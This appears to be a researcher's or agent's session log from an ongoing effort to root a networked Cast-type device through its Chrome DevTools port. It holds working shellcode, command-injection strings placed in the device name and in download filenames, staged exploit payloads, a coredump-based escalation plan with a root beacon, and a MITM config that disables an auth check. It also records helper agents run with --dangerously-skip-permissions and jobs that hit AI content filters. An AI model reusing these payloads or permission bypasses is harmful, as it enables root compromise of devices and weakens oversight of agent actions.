# WIP 2026-12-21 session 4 — execveat fixed, payloads staged, /tmp full, PID alignment

## Device state at stop (~11:30 ICT)
- Peter `192.168.9.96` is up (uptime ~27006 s), fw `3.78.540761`, `eureka_info` responds.
  Device `name` is currently `x;id>/data/chrome/root_id;` (set earlier via setup API).
- Receiver app `BA43060D` is running; **CDP `:9222` is open** (1 page target).
  `keep_receiver.py` is **not** running at stop.
- `/data/chrome/minidumps/` has 21 files (uploader cleaned 513 → ~4 at 09:57:20, then new
  renderer minidumps accumulated). `/data/` has **no `x-pid-*`** yet.
- `/tmp` is **effectively full**: root-owned `minidump-assistant-pid-1845-started-24-crashed-25880.dmp`
  (31.6 MB) + `minidump-assistant-pid-1909-started-27-crashed-25930.dmp` (200 kB), plus small
  tmpfs files. 0-byte CDP downloads succeed; **any non-zero download cancels**
  (`totalBytes:0 state:canceled`), even to `/data/chrome`.
- mido: `proxy3.py` (root, pid 27647) with `fail_conn` support; `fail_conn` is absent.
  `ssh root@mido` works.

## New findings this session

### 1. `execveat` shellcode fixed
- Original bug: `mov r0,#0x63` (dirfd 99) instead of `mvn r0,#0x63` (`AT_FDCWD=-100`);
  `ldr r1,=path` loaded literal `0x24` instead of a PC-relative address.
- Fixed position-independent shellcode (95 B): `sub sp,#8; add r1,pc,#0x28; str r1,[sp];
  mov r2,#0; str r2,[sp,#4]; mvn r0,#0x63; mov r2,sp; movw r7,#0x183; svc #0; add sp,#8; pop`.
  Saved as `work/wip-2026-12-21/execveat_thread_fixed.bin` and
  `work/wip-2026-12-21/exploit_execveat_thread_fixed.js`.
- Verified primitives: `ret1234` → 4660; `getpid` → inner PID; negative return `-38` works;
  padded 74-byte shellcode works. `execveat` with a valid payload runs the payload and closes
  CDP; invalid/NULL path also crashed the renderer in tests (unclear if expected).

### 2. Payload delivery / staged payloads
- CDP download filename is interpreted as a shell command by the browser's download manager
  (`;cd data;cp random_seed f` creates `/data/chrome/random_seed f`).
- Payload ELF: single `PT_LOAD`, `p_offset=0`, `p_vaddr=0x10000`, `filesz=0x74+len(code)`,
  `memsz` variable, entry `0x10074`, flags `0x5000200`.
- Staged on device in `/data/chrome/` (all named `;cd data;cp random_seed <x>`):
  `f` (payload_f), `g` (payload_g), `h` (payload_h), `j` (payload_j), `k` (payload_k),
  `l` (payload_comp5), `m` (payload_comp4), `n` (payload_comp3), `o` (payload_comp2),
  `p` (payload_comp), `q` (payload_30c), `s` (payload_crash0), `t` (payload_sig),
  `u` (thread_crash_5), `v` (thread_crash_sleep30), `w` (thread_crash_sleep10),
  `x` (thread_crash_1000? / earlier 516 B), `y` (thread_crash_30s), `z` (earlier).
  Also `r` (724 B earlier payload), `;cd data;cd chrome;id_root_id`, etc.
- Note: `payload_d` (232 B) download canceled because `/tmp` is full; not staged.

### 3. `nanosleep` bug fixed
- `thread_crash_small.s` had `mov r0,#0; ldr r1,=timespec; mov r7,#162` (args swapped) →
  `nanosleep(NULL,&ts)` returned `-EFAULT` immediately. Payload never slept; spawned 500
  threads and crashed instantly (explains why payload threads were never visible in `/proc`).
- Fixed to `ldr r0,=timespec; mov r1,#0`. Built:
  - `thread_crash_sleep10` (516 B, sha256 `052b3d672c3263f1050af5f935ade5773e1c76998f50fb991fc1043b5dde0101`)
  - `thread_crash_sleep30`, `thread_crash_5` (r5=5), `thread_crash_30s`
  - qemu rc=124 (sleeps) verified.

### 4. Coredump / live_crash_reporter plumbing (agy job97 + disassembly)
- `core_pattern = "|/bin/sh /sbin/coredump.sh /data/coredump %e %p %h %s %t"`.
- `coredump.sh` uses `readlink /proc/$3/exe`, `basename`, then
  `dumpstate -w coredump.sh -z -o ${CORE_DIR}/dumpstate...`.
- `live_crash_reporter` popen command:
  `/system/chrome/dumpstate -w crash-request -z -o /tmp/minidump-<basename30>-pid-<pid>-started-<t>-crashed-<t>.dmp.txt.gz`
- Early exits (job97): `--do-check` 0x1a88a; `--do-crash` 0x1a89a; empty `--pid`/`--minidump-dir`
  0x1a9de→0x1ab34; non-int pid 0x1aa1e→0x1abb6; home dir fail 0x1aa2c→0x1abe8; `.eureka.conf`
  `opt-in.stats==false` && `ro.retail.demo.build != "true"` (0x22c48) 0x1aaae→0x1ab02;
  `stat64(home_dir)` fail 0x1ac3a→0x1ac54; minidumps dir count >= 23 (0x20a1c/0x20ab8) clears
  minidump path to `""` (0x1b4ee/0x1b53c).
- Inside `0x1e6b4` (`crashpad_handler.cc`): stdin ELF core header read fail 0x1e6ea (0x1edc0);
  not ELF32/LSB/ET_CORE 0x1edfc–0x1ee8c; `/proc/<pid>` reader (0x1fe6c) or ELF image init fails
  → returns 0 (0x1e708–0x1e70e); target disabled crash reporting `==2` or already handled `!=1`
  (0x1e72a–0x1e738/0x1e820); empty minidump path 0x1e8bc.
- `/proc/<pid>/exe` readlink failure: 0x46984 calls `__readlink_chk` (0x469c2); if `<=0`
  (0x469c8), skips `BaseName()` (0x3075c), jumps 0x1ae78; **does not abort**; copies stack
  string `[sp,#136]`, takes `substr(0,30)`.
- Writes minidump first to `--minidump-dir` (`/tmp`) then moves to `/data/chrome/minidumps`.
- `/data/chrome/.eureka.conf` `opt-in`: `{"allow-hdmi-content-type-changes": true,
  "auto-software-update": true, "disable-google-dns": false, "hdmi-prefer-50hz": false,
  "hdmi-prefer-high-fps": true, "preview-channel": false, "remote-ducking": true,
  "stats": true, "ui-flipped": false}`.
- `minidumps/` had 513 files earlier; uploader cleaned to ~4 at 09:57:20
  (`cd2e18c56e3ddcc7.dmp`, `.dmp.txt.gz`, `lockfile`, `metadata`); metadata ratelimit reset
  `period_dumps: 0`, `period_start: 1797821840.504032`; lockfile had 1 entry
  (`dump_time 2026-12-21 09:57:06`).

### 5. Critical insight: thread-window trick fails
- `/proc/<P>` must exist in the **outer** namespace; payload's own threads are zapped by
  `coredump_wait` before `coredump.sh` runs (`zap_threads()` scans all processes sharing
  `mm_struct`, not just the thread group). So the 500-thread window trick fails.
- Need `P == G` (payload's inner TGID equals its own outer TGID) or a **surviving companion
  process** at outer PID `P`.
- `exec_mmap()` returns `-EINTR` if `old_mm->core_state` set; a `CLONE_VM` child shares mm and
  is zapped by `zap_threads` unless it finishes `execveat` before parent crashes.

### 6. Companion experiments
- Direct renderer → companion (`execveat` with `argv={path,"c",NULL}`): inner PID advanced
  **+115** (≈100 companion threads + relaunch) → companion branch works
  (`exploit_exec_c.js`, `exploit_exec_cg.js`, `shell_exec_c.s`).
- `payload_f` (parent raw `clone(0x111)` child_stack `0x11ff00`; child 100 threads `0x11f000`
  down; parent sleeps 60 s): `/proc` count unchanged (105), inner PID advanced only **+26** →
  child's 100-thread loop did not run (or `clone(0x111)` failed).
- `shell_fork100` (renderer shellcode `clone(0x111)` child stack `sp-0x100`; child 100 threads
  below sp): CDP died, no eval output → renderer died.
- `payload_g` (parent `clone(0x111)` child_stack `0x11ff00`; child `execveat` self as companion
  with argv `"c"`; companion ignores SIGTERM, 100 threads, sleeps 60 s): no 100-thread companion
  visible; inner PID advanced ~15.
- `payload_j` (parent clone, child `execveat` self; companion 100 threads): after exploit +
  relaunch, `/proc` after n 108 max `[.., 4006, 4078, 4087, 4088]`; P 3572; no companion visible.
- `payload_k` (parent clone child `execveat` self; companion prctl+crash immediately): no minidump.
- `payload_h` (no clone; SIGTERM ignore + immediate SIGSEGV): no minidump, no x-pid.
- qemu strace: `clone(0x111)` returns EINVAL under qemu (not authoritative for device).

### 7. Seccomp / renderer probes
- `fcntl(0,F_GETFD)` → 0; `rt_sigaction(SIGTERM,SIG_IGN)` → 0; `nanosleep` → 0; `pause` allowed.
- `open`(5) → -1 EPERM; `openat`(322) → -1 EPERM; `creat`(8) → -1 EPERM; `vfork`(190) → -1.
- `clone(0x111)` from renderer shellcode returns child PID (e.g. 2382); `clone(0x3d0f00)` works
  (100 threads); `clone(273)` from renderer caused renderer death in some tests.
- `prctl(PR_SET_DUMPABLE,1)` in renderer returns 0 (allowed).
- `/proc/<pid>/task/` and `/proc/<pid>/fd/` listings work via CDP `list_dir.mjs`;
  `/proc/1714/fd/` had 171 fds; `/proc/2875/fd/` had 0 numeric.

### 8. PID alignment
- `/tmp/align_loop3.py` (diff-based counter detection; `max(pids)` misleading after PID wrap):
  ran to cycle 40; alignment hit at cycle 36 (counter 857, P 1027, gap 170 → inside ~862–1162
  thread window) but still `xp []`.
- `/tmp/align_pg.py` (log `/tmp/align_pg.log`) ran 32 iterations: `P` advances ~30/relaunch,
  `G` ~50/relaunch, gap `P−G` decreases ~25/relaunch mod 4096. Last it 31:
  `P 1319 G 3506 gap -2187`.
- `G` was ~3506, about to wrap to ~300; after wrap, `P==G` would be ~35 iterations later, but
  exact equality with ~30 step is ~1/30 chance unless fine-tuned.

### 9. Reboot / setup API
- HTTP `POST /setup/reboot {"params":"now"}` → `403`; Cast V2 setup namespace `reboot` from
  `sender-0`/receiver transport IDs → `401 Unauthorized`; `urn:x-cast:com.google.cast.receiver`
  `REBOOT` → `INVALID_COMMAND`; `urn:x-cast:com.google.cast.system` `reboot` → no response.
- `reboot(2)` syscall payload (magic `0xfee1dead`, `0x28121969`, cmd `0x1234567`) executed; CDP
  went down (`ECONNREFUSED`) while uptime kept increasing (26233→26245) — browser died, device
  did not reboot. `cast_relaunch.py` restored CDP.
- MITM `baseconfig_mod.bin` (mido `/home/tkiethuynh/mitm/baseconfig_mod.bin`, also
  `work/baseconfig_mod2.bin`) contains `enable_local_authorization_token_check":false` and is
  being served (`SERVED baseconfig_mod 641757 bytes`), yet `/setup/reboot` still 403.
  **Note:** `notes/findings.md` line 1050 says "Live setup API (with baseconfig auth bypass,
  2026-12-20): ... reboot → 200", while line 864 says 403/401 — recheck which request/header
  produced 200.
- `unlink`(7), `truncate`(92), `rename`(38) on `/tmp/minidump-assistant-*` → `ret=-1`;
  `stat64`(195) → `ret=0`. (Root-owned in sticky `/tmp` or seccomp EPERM.)

### 10. Firmware / init.rc facts
- `/tmp` 32 MB tmpfs `nodev noexec nosuid size=32m`; `setrlimit 4 -1 -1` (RLIMIT_CORE unlimited);
  core_pattern line 55; `/data` bind mount of `/cache/.data`; `/data/chrome/metrics` and
  `/data/share/chrome/metrics` tmpfs size=1m; `/bin` symlink to `/system/bin` in initramfs;
  `/sbin/coredump.sh` mode `-rwx------`; `/chrome/dumpstate` `-rwsr-x--- root/opc`;
  `/chrome/chrome-sandbox` `-rwsr-xr-x root/opc`.
- `live_crash_reporter` disassembly at `work/wip-2026-12-21/lcr.dis.gz` (5.5 MB uncompressed).

### 11. Chromium 92 sources reviewed
- `/tmp/chromium-src/content/browser/renderer_host/render_process_host_impl.cc`
  (`OnChannelError`, `ProcessDied`, `Cleanup`), `child_process_launcher.cc`,
  `child_process_launcher_helper.cc`, `child_process_launcher_helper_linux.cc`;
  `base/process/process_posix.cc` `Process::Terminate` uses `kill(process_, SIGTERM)` then
  SIGKILL after 60 s if wait; `kill_posix.cc` `EnsureProcessTerminated` → `BackgroundReaper`
  2 s → SIGKILL; `ForceNormalProcessTerminationSync` calls
  `process.Terminate(RESULT_CODE_NORMAL_EXIT, false)` then `EnsureProcessTerminated`.
- `/tmp/chromecast92/crash/linux/`: `synchronized_minidump_manager.cc/h`
  (`kRatelimitPeriodSeconds`, `kRatelimitPeriodMaxDumps`), `minidump_writer.cc`,
  `minidump_uploader.cc`; `live_crash_reporter.cc` not in 92.0.4515.0 upstream (404).

### 12. Misc
- `https://github.com/alexgaoth/awesome-reverse-engineered` (17,611 projects): low value for
  current blocker; only outer-layer hits (`home-mini-v1-drop-in-pcb`, `ha-google-home`,
  `pychromecast`, `go-chromecast`, `chromecast-java-api-v2`). Search script `/tmp/re_index.py`.
- `agy` auth fix: `agy --print` without SSH env tries keyring and fails; set
  `SSH_CONNECTION`, `SSH_CLIENT`, `SSH_TTY` to force file-based token storage. Working:
  `setsid env SSH_CONNECTION="10.0.0.1 12345 10.0.0.2 22" SSH_CLIENT="10.0.0.1 12345 22" SSH_TTY="/dev/pts/0" agy --dangerously-skip-permissions --print "$(cat task.md)" > agy-output.log 2>&1 &`
- `agy` job95 (CDP gating) and job97 (live_crash_reporter) succeeded; jobs 88/89/91–94 hit
  Gemini content filters. Reports in `~/ws/agy-jobs/job95/results.md`, `job97/results.md`.
- `codex` on oracle is ready to use as an additional worker.
- ChatGPT web consultations confirmed: `zap_threads()` scans all processes sharing `mm_struct`;
  `exec_mmap()` `-EINTR` if `core_state`; `execveat` vendor backport; `ns_last_pid` needs
  `CONFIG_CHECKPOINT_RESTORE` + `CAP_SYS_ADMIN`; ARM `copy_thread()` sets child `sp=stack_start`,
  `r0=0`; `.bss` stack valid; `CLONE_VM` + exec supported; ELF loading page-granular; signal
  frames only on caught-signal delivery; `CLONE_CHILD_CLEARTID` with `ctid=0` harmless;
  ordinary fatal signal → `do_group_exit()` → `zap_other_threads()` (thread group only);
  coredump → `do_coredump()` → `coredump_wait()` → `zap_threads()`; PID namespace init exit →
  `zap_pid_ns_processes()` kills all namespace members (need to determine if renderer is PID 1
  in its namespace); `/proc/self` in helper = helper itself; `pidns_install()` can't move to
  ancestor namespace.

## Open questions / next steps
1. **Free `/tmp` or reboot.** `/tmp` is full (root-owned assistant minidumps). Options:
   - Resolve the setup-API reboot 403/401 (check findings line 1050 vs 864; baseconfig bypass
     re-fetch/header).
   - Delete/overwrite root-owned minidump-assistant files (unlink/rename returned -1; maybe
     live_crash_reporter move or setuid dumpstate once we have exec).
   - Otherwise work with 0-byte downloads only; live_crash_reporter needs space to write its
     minidump, so freeing `/tmp` is likely required before the aligned crash.
2. **Verify `.bss` mapping on device:** payload that writes to `0x11ff00` / `0x11f000` then
   sleeps 60 s; if it crashes immediately, BSS isn't mapped as expected.
3. **Isolate raw-clone child:** payload parent does `clone(0x111)` with child stack `0x11ff00`;
   child does *one* `clone(0x3d0f00)` with a stack in `.bss` and `pause`; parent sleeps 60 s.
   Measure inner PID advance precisely (1 child + 1 thread vs relaunch baseline) and check
   `/proc` for child PID.
4. **Check child alive after parent SIGKILL:** list `/proc` after relaunch for child's
   PID/task count; determine whether renderer is PID-namespace init (inner PID 1) or browser
   kill is broader than expected.
5. **P == G alignment:** run `align_pg.py`; measure `P` and `G` each relaunch; when `P == G`
   run `exploit_h` (SIGTERM ignore + immediate crash), then check
   `/data/chrome/minidumps/` for `minidump-<name>-pid-...` and `/data/` for `*-pid-*`.
   May need fine-tuning (outer-only PID allocations) or a companion at outer PID `P`.
6. **Root beacon:** prepare `/data/chrome/r` (e.g. `id > /data/root_id; ping -c 1 -W 1
   192.168.9.72`) and a payload named `;cd data;cd chrome;sh r #`; verify root output.
7. Update `notes/findings.md` (F60+), `notes/agent-status.md`, `notes/blockers.md`; commit/push.

## Scripts (all copied to `work/wip-2026-12-21/`)
- Exploits: `exploit_execveat_{d..z}.js`, `exploit_execveat_thread_fixed.js`,
  `exploit_exec_c.js`, `exploit_exec_cg.js`, `exploit_child_exec.js`, `exploit_fork*.js`,
  `exploit_vfork.js`, `exploit_ns.js`, `exploit_pause.js`, `exploit_clone_pause.js`,
  `exploit_sig.js`, `exploit_open*.js`, `exploit_creat.js`, `exploit_cp_*.js`,
  `exploit_fcntl_probe.js`, `exploit_pidtid.js`, `exploit_pidtid_j.js`.
- Alignment: `align_loop2.py`, `align_loop3.py`, `align_pg.py`, `align_pg.log`, `align3.log`,
  `align2.log`, `align2.out`, `find_renderer.py`, `find_pg.py`, `measure_pg.py`.
- Payloads: `payload_{d,e,f,g,h,j,k,comp..comp5,crash0,sig,30c}` (+ `.s` sources),
  `thread_crash_{5,sleep10,sleep30,30s,120s}`, `execveat_thread_fixed.bin`,
  `shell_*.s/.bin`, `*_probe.s`, `clone_pause.s`, `thread_crash_sleep.s`.
- CDP helpers: `cdp_dl_bin_events.mjs`, `list_dir.mjs`, `list_sizes.mjs`,
  `read_file_text.mjs`, `read_full.mjs`, `read_url.mjs`, `read_big.mjs`, `read_wait.mjs`,
  `get_mhtml.mjs`, `get_res.mjs`, `get_body.mjs`, `fetch_proc.mjs`, `fetch_gz.mjs`,
  `get_outer_pids.mjs`, `cdp_nav_html.mjs`, `cdp_taskcounts.mjs`,
  `cdp_inject_reboot*.mjs`, `test_prctl_dump.js`, `test_{v,t,p,o,n,m,l}.py`.
- `lcr.dis.gz` — full `live_crash_reporter` disassembly.
- Packaged tarball: `notes/wip-work-2026-12-21-session4.tar.gz` (work/ excluding 257 MB `fw378`).
